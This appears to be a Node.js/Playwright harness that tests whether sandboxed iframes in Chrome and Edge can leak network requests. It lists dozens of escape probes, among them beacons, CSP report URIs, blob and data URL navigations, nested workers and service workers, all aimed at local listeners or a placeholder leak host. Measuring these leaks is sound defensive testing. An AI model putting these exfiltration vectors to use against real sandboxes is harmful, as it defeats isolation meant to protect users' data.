import http from 'node:http';
import net from 'node:net';
import dgram from 'node:dgram';
import fs from 'node:fs';
import zlib from 'node:zlib';
import { chromium } from 'playwright';
import { VECTORS, js } from './vectors.mjs';

const BASE = 9100;
const HOST = 'http://localhost:8000';
const SBX = 'http://127.0.0.1:8001';
const PROBES = {
  ...VECTORS,
  dns_prefetch: u => `<link rel="dns-prefetch" href="${u}">`,
  dictionary: u => `<link rel="compression-dictionary" href="${u}">`,
  attributionsrc: u => `<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" attributionsrc="${u}">`,
  css_image_set: u => `<div style="width:9px;height:9px;background:image-set(url(${u}) 1x)"></div>`,
  svg_feimage: u => `<svg width=9 height=9><filter id=f><feImage href="${u}"/></filter><rect width=9 height=9 filter="url(#f)"/></svg>`,
  websocketstream: u => js(`new WebSocketStream('${u.replace('http', 'ws')}')`),
  pagehide_beacon: u => js(`addEventListener('pagehide',()=>navigator.sendBeacon('${u}','x'));location.href='about:blank'`),
  meta_csp_report: u => `<meta http-equiv="Content-Security-Policy" content="img-src 'none'; report-uri ${u}"><img src="data:,x">`,
  nav_blob_then_fetch: u => js(`location.href=URL.createObjectURL(new Blob(["<script>fetch('${u}')<\\/script>"],{type:'text/html'}))`),
  nav_data_then_fetch: u => js(`location.href="data:text/html,<script>fetch('${u}')<\\/script>"`),
  nav_js_url_fetch: u => js(`location.href="javascript:fetch('${u}');void 0"`),
  worker_blob_ws: u => js(`new Worker(URL.createObjectURL(new Blob(["new WebSocket('${u.replace('http', 'ws')}')"])))`),
  worker_nested_blob: u => js(`new Worker(URL.createObjectURL(new Blob(["new Worker(URL.createObjectURL(new Blob([\\"fetch('${u}')\\"])))"])))`),
  worker_import: u => js(`new Worker(URL.createObjectURL(new Blob(["importScripts('${u}')"])))`),
  click_blank: u => `<a id=a href="${u}" target=_blank style="position:fixed;inset:0;display:block">x</a>`,
  click_self: u => `<a id=a href="${u}" style="position:fixed;inset:0;display:block">x</a>`,
  click_top: u => `<a id=a href="${u}" target=_top style="position:fixed;inset:0;display:block">x</a>`,
  click_ping: u => `<a id=a href="#x" ping="${u}" style="position:fixed;inset:0;display:block">x</a>`,
  click_download: u => `<a id=a href="${u}" download style="position:fixed;inset:0;display:block">x</a>`,
  nav_sameorigin_noheader: u => js(`location.href='/noheader/page?u=${encodeURIComponent(u)}'`),
  nested_sameorigin_noheader: u => `<iframe src="/noheader/page?u=${encodeURIComponent(u)}"></iframe>`,
  worker_url_noheader: u => js(`new Worker('/noheader/w.js?u=${encodeURIComponent(u)}')`),
  worker_url_ws_noheader: u => js(`new Worker('/noheader/w.js?ws=1&u=${encodeURIComponent(u)}')`),
  sw_register_noheader: u => js(`navigator.serviceWorker.register('/noheader/sw.js?u=${encodeURIComponent(u)}')`),
};
const INNER_CSP = "default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; form-action 'none'; base-uri 'none'; frame-src 'none'; child-src 'none'; worker-src 'none'; manifest-src 'none'; webrtc 'block'";
const STRATEGIES = {
  control_sandbox_only: { sandbox: 'allow-scripts' },
  full_stack: { sandbox: 'allow-scripts', allowlist: '()', csp: INNER_CSP, hostFrameSrc: true },
};
const SNAMES = Object.keys(STRATEGIES);
const NAMES = Object.keys(PROBES);
const portOf = (si, n) => BASE + si * 100 + NAMES.indexOf(n);
const DNS = process.env.MODE === 'dns';
const urlFor = (si, n) => DNS ? `http://p${si}-${NAMES.indexOf(n)}.wi-probe.example.com/leak` : `http://127.0.0.1:${portOf(si, n)}/leak`;

let SI = 0;
const hits = new Map();
const record = (port, what) => {
  const si = Math.floor((port - BASE) / 100);
  if (si !== SI) return;
  const n = NAMES[(port - BASE) % 100];
  if (!hits.has(n)) hits.set(n, []);
  hits.get(n).push(what);
};
if (!DNS) for (let si = 0; si < SNAMES.length; si++) for (const n of NAMES) {
  const p = portOf(si, n);
  net.createServer(s => {
    record(p, 'tcp');
    s.once('data', d => { record(p, d.toString('latin1').split('\r\n')[0].slice(0, 50)); s.end('HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n'); });
    s.on('error', () => {});
  }).listen(p, '127.0.0.1');
  const u = dgram.createSocket('udp4');
  u.on('message', m => record(p, `udp ${m.length}B`));
  u.bind(p, '127.0.0.1');
}

const page = b => `<!doctype html><html><head></head><body>${b}</body></html>`;
const handler = (req, res) => {
  const url = new URL(req.url, 'http://x');
  const [, kind, strat, n] = url.pathname.split('/');
  if (kind === 'noheader') {
    const u = url.searchParams.get('u');
    if (strat === 'page') { res.writeHead(200, { 'content-type': 'text/html' }); return res.end(page(`<script>fetch('${u}')</script>`)); }
    const body = url.searchParams.get('ws') ? `new WebSocket('${u.replace('http', 'ws')}')` : `fetch('${u}')`;
    res.writeHead(200, { 'content-type': 'text/javascript' });
    return res.end(body);
  }
  const S = STRATEGIES[strat];
  if (!S || !PROBES[n]) return res.writeHead(404).end();
  const si = SNAMES.indexOf(strat);
  const h = { 'content-type': 'text/html' };
  if (kind === 'host') {
    if (S.hostFrameSrc) h['content-security-policy'] = `frame-src ${SBX}`;
    res.writeHead(200, h);
    return res.end(page(`<iframe sandbox="${S.sandbox}" style="width:300px;height:300px" src="${SBX}/frame/${strat}/${n}"></iframe>`));
  }
  if (S.csp) h['content-security-policy'] = `${S.csp}; sandbox ${S.sandbox}`;
  if (S.allowlist) h['connection-allowlist'] = S.allowlist;
  res.writeHead(200, h);
  res.end(page(PROBES[n](urlFor(si, n), portOf(si, n))));
};
http.createServer(handler).listen(8000, 'localhost');
http.createServer(handler).listen(8001, '127.0.0.1');

const BROWSERS = {
  chrome156: '/nix/store/72ajwyw507cb3j0b4vblgplsd5s7b90a-google-chrome-156.0.8078.73/bin/google-chrome-stable',
  edge156: '/nix/store/mhw8psz51bs7nbzqq1ak30yx2jvswp09-microsoft-edge-156.0.4314.42/bin/microsoft-edge-stable',
};
const OUTDIR = process.env.OUTDIR;
const results = {};
for (const [bn, executablePath] of Object.entries(BROWSERS)) {
  results[bn] = {};
  for (const strat of SNAMES) {
    SI = SNAMES.indexOf(strat);
    hits.clear();
    const netlog = `${OUTDIR}/netlog-${bn}-${strat}.json`;
    const browser = await chromium.launch({ executablePath, args: DNS ? [`--log-net-log=${netlog}`, '--net-log-capture-mode=Everything'] : [] });
    const ctx = await browser.newContext();
    const queue = [...NAMES].reverse();
    await Promise.all(Array.from({ length: 10 }, async () => {
      while (queue.length) {
        const n = queue.pop();
        const p = await ctx.newPage();
        await p.goto(`${HOST}/host/${strat}/${n}`).catch(() => {});
        await p.waitForTimeout(800);
        if (n.startsWith('click_')) await p.mouse.click(100, 100).catch(() => {});
        await p.waitForTimeout(2500);
        await p.close().catch(() => {});
      }
    }));
    await new Promise(r => setTimeout(r, 1500));
    await ctx.close();
    await browser.close();
    await new Promise(r => setTimeout(r, 800));
    if (DNS) {
      const log = fs.readFileSync(netlog, 'latin1');
      const seen = new Set([...log.matchAll(/p(\d+)-(\d+)\.wi-probe\.example\.com/g)].filter(m => +m[1] === SI).map(m => NAMES[+m[2]]));
      results[bn][strat] = [...seen].sort();
    } else {
      results[bn][strat] = Object.fromEntries([...hits].map(([k, v]) => [k, [...new Set(v)]]));
    }
    const keys = DNS ? results[bn][strat] : Object.keys(results[bn][strat]);
    console.log(bn, strat, keys.length, keys.join(', ') || 'NONE');
  }
}
fs.writeFileSync(`${OUTDIR}/results3-${DNS ? 'dns' : 'net'}.json`, JSON.stringify(results, null, 1));
process.exit(0);
